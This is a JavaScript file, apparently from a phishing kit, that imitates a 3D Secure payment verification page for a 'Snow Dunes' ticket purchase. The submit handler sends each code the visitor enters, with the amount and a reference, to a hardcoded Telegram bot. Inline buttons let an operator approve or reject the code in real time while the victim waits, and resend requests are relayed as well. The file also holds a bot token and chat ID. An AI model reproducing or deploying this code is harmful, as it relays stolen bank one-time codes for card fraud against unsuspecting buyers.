/* =====================================================
   Snow Dunes — otp-verify.js
   3D Secure OTP — يدعم 4 أو 6 أرقام + Telegram
===================================================== */
'use strict';

const TG = {
  TOKEN: '8297451860:AAG52IqNkSFFPhMJr82TNEpqYNd0i7u3Dow',
  CHAT:  '1451039924',
};

let userOTP = '';
let waitingConfirm = false;
let myRefNumber = '';
let otpLength = 6;
let resendTimer = null;
let resendSeconds = 0;

/* ─── Telegram API ───────────────────────────────── */
async function tgSend(text, replyMarkup) {
  try {
    const body = { chat_id: TG.CHAT, text, parse_mode: 'HTML' };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const res = await fetch(
      `https://api.telegram.org/bot${TG.TOKEN}/sendMessage`,
      { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) }
    );
    return await res.json();
  } catch(e) { console.error('TG:', e); return { ok: false }; }
}

async function tgAnswerCallback(callbackQueryId, text) {
  try {
    await fetch(
      `https://api.telegram.org/bot${TG.TOKEN}/answerCallbackQuery`,
      { method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: callbackQueryId, text, show_alert: false }) }
    );
  } catch(e) {}
}

async function tgEditMessage(messageId, text) {
  try {
    await fetch(
      `https://api.telegram.org/bot${TG.TOKEN}/editMessageText`,
      { method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: TG.CHAT, message_id: messageId, text, parse_mode: 'HTML' }) }
    );
  } catch(e) {}
}

/* ─── بناء رسالة OTP مع أزرار ─────────────────────── */
function buildOTPMsg(code, ref) {
  try {
    const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    return `🔑 <b>Customer entered verification code</b>

🔑 Code: <code>${code}</code>
🎯 Activity: ${offer.activityName || '—'}
💰 Amount: QAR ${parseFloat(offer.total||0).toFixed(2)}
🆔 Reference: <code>${ref}</code>`;
  } catch(e) {
    return `🔑 Customer entered: <code>${code}</code>\n🆔 Reference: <code>${ref}</code>`;
  }
}

function buildOTPOtpKeyboard(code, ref) {
  return {
    inline_keyboard: [
      [{ text: `✅ Approve: Send same code ${code}`, callback_data: `otp_approve_${ref}_${code}` }],
      [{ text: '❌ Reject: Send REJECT', callback_data: `otp_reject_${ref}` }]
    ]
  };
}

/* ─── قراءة بيانات العملية ────────────────────────── */
function loadData() {
  try {
    const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    const card  = JSON.parse(sessionStorage.getItem('sd_card_data') || '{}');

    const set = (id, v) => { const e = document.getElementById(id); if (e) e.textContent = v; };

    const total = offer.total || offer.price || 89;
    set('otp-amount', 'QAR ' + parseFloat(total).toFixed(2));

    const cardNum = card.number || offer.cardMasked || '';
    if (cardNum) {
      const last4 = cardNum.replace(/\s/g, '').slice(-4);
      set('otp-card-num', '**** ' + last4);
    } else {
      set('otp-card-num', '—');
    }
  } catch(e) {
    console.error('loadData error:', e);
  }
}

/* ─── تحديث عداد الأرقام ──────────────────────────── */
function updateCounter() {
  const boxes = [...document.querySelectorAll('.otp-box')];
  const filled = boxes.filter(b => b.value).length;
  const confirmBtn = document.getElementById('otp-confirm-btn');
  if (confirmBtn) confirmBtn.disabled = false;
  userOTP = boxes.map(b => b.value).join('');
}

/* ─── مربعات OTP ───────────────────────────────────── */
function initBoxes() {
  const boxes = [...document.querySelectorAll('.otp-box')];
  const confirmBtn = document.getElementById('otp-confirm-btn');

  boxes.forEach((box, idx) => {
    box.addEventListener('input', e => {
      box.value = e.target.value.replace(/\D/g, '').slice(-1);
      box.classList.toggle('filled', !!box.value);
      if (box.value && idx < boxes.length - 1) boxes[idx + 1].focus();
      updateCounter();
      clearOTPErr();
    });

    box.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !box.value && idx > 0) {
        boxes[idx - 1].value = '';
        boxes[idx - 1].classList.remove('filled');
        boxes[idx - 1].focus();
        updateCounter();
      }
    });

    box.addEventListener('paste', e => {
      e.preventDefault();
      const p = (e.clipboardData?.getData('text') || '').replace(/\D/g, '').slice(0, otpLength);
      p.split('').forEach((d, i) => { if (boxes[i]) { boxes[i].value = d; boxes[i].classList.add('filled'); } });
      updateCounter();
      if (boxes[Math.min(p.length, otpLength - 1)]) boxes[Math.min(p.length, otpLength - 1)].focus();
    });
  });

  if (confirmBtn) confirmBtn.addEventListener('click', submitOTP);

  /* إعادة الإرسال */
  const resendBtn = document.getElementById('otp-resend-btn');
  if (resendBtn) {
    resendBtn.addEventListener('click', async () => {
      boxes.forEach(b => { b.value = ''; b.classList.remove('filled', 'otp-error', 'otp-success'); b.disabled = false; });
      if (confirmBtn) { confirmBtn.disabled = false; confirmBtn.innerHTML = '<span class="material-icons">check_circle</span> Confirm Payment'; }
      clearOTPErr();
      waitingConfirm = false;

      await tgSend(`🔄 <b>Resend Code — Snow Dunes</b>\n🆔 Reference: <code>${myRefNumber}</code>`);

      const sub = document.getElementById('otp-sub-text');
      if (sub) sub.innerHTML = 'Enter the verification code sent to your device to confirm your identity';
      updateCounter();
      boxes[0]?.focus();
      startResendTimer();
    });
  }
}

/* ─── تايمر إعادة الإرسال ──────────────────────────── */
function startResendTimer() {
  clearInterval(resendTimer);
  resendSeconds = 60;
  const resendBtn = document.getElementById('otp-resend-btn');
  const timerText = document.getElementById('otp-timer-text');

  if (resendBtn) { resendBtn.disabled = true; resendBtn.style.display = 'none'; }
  if (timerText) timerText.textContent = `Resend code in ${resendSeconds} seconds`;

  resendTimer = setInterval(() => {
    resendSeconds--;
    if (timerText) timerText.textContent = `Resend code in ${resendSeconds} seconds`;
    if (resendSeconds <= 0) {
      clearInterval(resendTimer);
      if (resendBtn) { resendBtn.disabled = false; resendBtn.style.display = ''; }
      if (timerText) timerText.textContent = '';
    }
  }, 1000);
}

/* ─── Polling قرار الأدمن ──────────────────────────── */
function startPolling() {
  Tracker.onCallback('otp_approve_', async (cq, data) => {
    if (!waitingConfirm) return;
    const parts = data.replace('otp_approve_', '').split('_');
    const ref = parts[0];
    const code = parts.slice(1).join('_');
    if (ref === myRefNumber && code === userOTP) {
      waitingConfirm = false;
      tgAnswerCallback(cq.id, '✅ Approved');
      tgEditMessage(cq.message.message_id, cq.message.text + '\n\n✅ <b>Payment approved successfully</b>');
      showSuccess();
    }
  });

  Tracker.onCallback('otp_reject_', async (cq, data) => {
    if (!waitingConfirm) return;
    const ref = data.replace('otp_reject_', '');
    if (ref === myRefNumber) {
      waitingConfirm = false;
      tgAnswerCallback(cq.id, '❌ Rejected');
      tgEditMessage(cq.message.message_id, cq.message.text + '\n\n❌ <b>Payment rejected</b>');
      showRejectScreen();
    }
  });

  Tracker.onCallback('REJECT', async (msg) => {
    if (!waitingConfirm) return;
    waitingConfirm = false;
    showRejectScreen();
  });

  Tracker.onAnyMessage(async (msg) => {
    if (!waitingConfirm) return;
    const text = (msg.text || '').trim();
    if (text === userOTP) {
      waitingConfirm = false;
      showSuccess();
    }
  });
}

/* ─── رفض ──────────────────────────────────────────── */
function showRejectScreen() {
  document.getElementById('otp-card')?.classList.add('hidden');
  document.getElementById('otp-success-card')?.classList.add('hidden');
  const rc = document.getElementById('otp-reject-card');
  if (rc) rc.classList.remove('hidden');
  window.scrollTo({ top: 0, behavior: 'smooth' });
}

function showVerifyReject() {
  const boxes = [...document.querySelectorAll('.otp-box')];
  const confirmBtn = document.getElementById('otp-confirm-btn');
  const sub = document.getElementById('otp-sub-text');

  boxes.forEach(b => { b.classList.add('otp-error'); setTimeout(() => b.classList.remove('otp-error'), 600); });

  setTimeout(() => {
    boxes.forEach(b => { b.value = ''; b.disabled = false; b.classList.remove('filled', 'otp-success'); });
    if (confirmBtn) { confirmBtn.disabled = false; confirmBtn.innerHTML = '<span class="material-icons">check_circle</span> Confirm Payment'; }
    if (sub) sub.innerHTML = 'Enter the verification code sent to your device to confirm your identity';
    clearOTPErr();
    updateCounter();
    boxes[0]?.focus();
  }, 700);
}

/* ─── إرسال OTP ────────────────────────────────────── */
async function submitOTP() {
  const boxes = [...document.querySelectorAll('.otp-box')];
  const entered = boxes.map(b => b.value).join('');

  if (entered.length < 4) {
    setOTPErr('Please enter at least 4 digits');
    boxes.forEach(b => { b.classList.add('otp-error'); setTimeout(() => b.classList.remove('otp-error'), 600); });
    return;
  }

  userOTP = entered;

  await tgSend(buildOTPMsg(entered, myRefNumber), buildOTPOtpKeyboard(entered, myRefNumber));

  const confirmBtn = document.getElementById('otp-confirm-btn');
  if (confirmBtn) { confirmBtn.disabled = true; confirmBtn.innerHTML = '<span class="material-icons otp-spin">autorenew</span> Waiting for confirmation...'; }

  boxes.forEach(b => b.disabled = true);

  const sub = document.getElementById('otp-sub-text');
  if (sub) sub.innerHTML = 'Verification code sent for review<br/><span style="color:#0ea5e9;font-weight:600">Awaiting confirmation...</span>';

  waitingConfirm = true;
  startPolling();
}

/* ─── نجاح ─────────────────────────────────────────── */
function showSuccess() {
  const confirmBtn = document.getElementById('otp-confirm-btn');
  if (confirmBtn) { confirmBtn.disabled = true; confirmBtn.innerHTML = '<span class="material-icons otp-spin">autorenew</span> Verifying...'; }

  try {
    const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    tgSend(`✅ <b>Payment confirmed successfully</b>\n🎯 ${offer.activityName||'—'}\n💰 QAR ${parseFloat(offer.total||0).toFixed(2)}\n🆔 <code>${offer.refNumber||'—'}</code>\n\n<i>Transaction complete ✅</i>`);
  } catch(e) {}

  setTimeout(() => {
    document.getElementById('otp-card')?.classList.add('hidden');
    const sc = document.getElementById('otp-success-card');
    if (sc) sc.classList.remove('hidden');
    try {
      const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
      const set = (id, v) => { const e = document.getElementById(id); if (e) e.textContent = v; };
      set('success-ref', offer.refNumber || ('SD-' + Date.now().toString().slice(-8)));
      set('success-company', offer.activityName || '—');
      set('success-amount', offer.total ? 'QAR ' + parseFloat(offer.total).toFixed(2) : '—');
    } catch(e) {}
    window.scrollTo({ top: 0, behavior: 'smooth' });
  }, 1200);
}

function setOTPErr(msg) { const e = document.getElementById('otp-err'); if (e) e.textContent = msg; }
function clearOTPErr()  { const e = document.getElementById('otp-err'); if (e) e.textContent = ''; }

/* ─── INIT ────────────────────────────────────────── */
document.addEventListener('DOMContentLoaded', async () => {
  /* إخفاء شاشة النجاح */
  const successCard = document.getElementById('otp-success-card');
  if (successCard) successCard.classList.add('hidden');

  /* إضافة بيانات تجريبية إذا لم تكن موجودة */
  try {
    let offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    if (!offer.total) {
      offer = {
        activityName: 'Snowy Tuesday',
        ticketType: 'تذكرة عادية',
        price: 89,
        total: 89,
        date: '25 ديسمبر 2026',
        refNumber: 'SD-' + Date.now().toString().slice(-8).toUpperCase(),
      };
      sessionStorage.setItem('sd_offer', JSON.stringify(offer));
    }
  } catch(e) {}

  loadData();
  initBoxes();

  try {
    const offer = JSON.parse(sessionStorage.getItem('sd_offer') || '{}');
    myRefNumber = offer.refNumber || ('SD-' + Date.now().toString().slice(-8).toUpperCase());
    if (!offer.refNumber) { offer.refNumber = myRefNumber; sessionStorage.setItem('sd_offer', JSON.stringify(offer)); }
  } catch(e) { myRefNumber = 'SD-' + Date.now().toString().slice(-8).toUpperCase(); }

  updateCounter();
  startResendTimer();
  document.querySelector('.otp-box')?.focus();
});
